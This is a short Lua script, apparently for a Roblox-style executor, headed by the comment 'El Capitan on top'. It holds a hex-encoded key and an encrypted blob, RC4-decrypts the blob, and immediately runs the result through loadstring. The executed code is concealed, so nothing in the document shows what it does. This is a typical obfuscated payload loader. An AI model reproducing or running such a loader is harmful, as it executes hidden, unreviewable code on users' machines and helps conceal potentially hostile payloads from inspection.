--[[ ⚓ El Capitan on top ]]
local k="0d9f9ea3302ef4a8e4c7f939b8b8f4df336668957e0621dd9b9e152ab40d3c18"
local d="e092f034c8d8750fc5df1a4ed37bd51eb2390878842e5169fdc5ee23c2bd8dceb17c30cb6237e234c2d4e621f97e164ed5ed2ec7da7e239fdcc19fd97cd51f70f3db7ac051e9c9669f6125087170978d38467fb5048fb0b5ef2ca6f60554728ce5048bf0c5e257b8b8d843e22ce3ed5f3074b42637a1746f1abc862cb07da99448cfbaafb5423e52deda8a5d404bc5ef5ddec1a3f4e264d56b6d92400c606e765e043e3905a283c3049ca721b1ef44d2224e1ee16442f412137349d933db1fef758f4b9d1a1e9d132742d00bc6019cfb3a268c247676ced536be909e4b20a1a3646ebbec4cb2222dd81a48f283ae99150c39e42abc6c7090350976891675d88a7cf0d23eca3c4d3c0368101e4d76846352caa1e5f8b044ca1b62e541d224ed7c3baf46fead62530ddfaa0bddc6f7db7bc04920e6b5a1e8c31a0844dbbc116b30de303da9de1cc9cee7f38d94f2e859fdef6af36e8b31c54d4bcdd95f82914c579bb230f9518935979f4e49981b70aae6908e85fe6abd5c1852996b6af310f4054f1d5ae137191c1826ebbcf0b98fd3545f7fe02a5c9c5c07789f658fad7ee23b55306a9d09c7cdcc25712805c31045bed71320e169586bae512921b568dcf870aa0e48b5d0d720f36e0b46aff00abec2a73666722e00ea255172f2e05200c01f3bf943c299052e0ac6c1af95e6a81f4898037c87785ea7db73879a023af9399990285c91924eddab6d75f08ac508c381ab5782dc227db84bb3f7b1ccf98de857da40b84e8eace218aa8f56a689793ce9acc976a80185211c59892717ca9a9c8c5d395102d3536d34ed6248a6e0b0d6c3a5be10e4cd3a"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
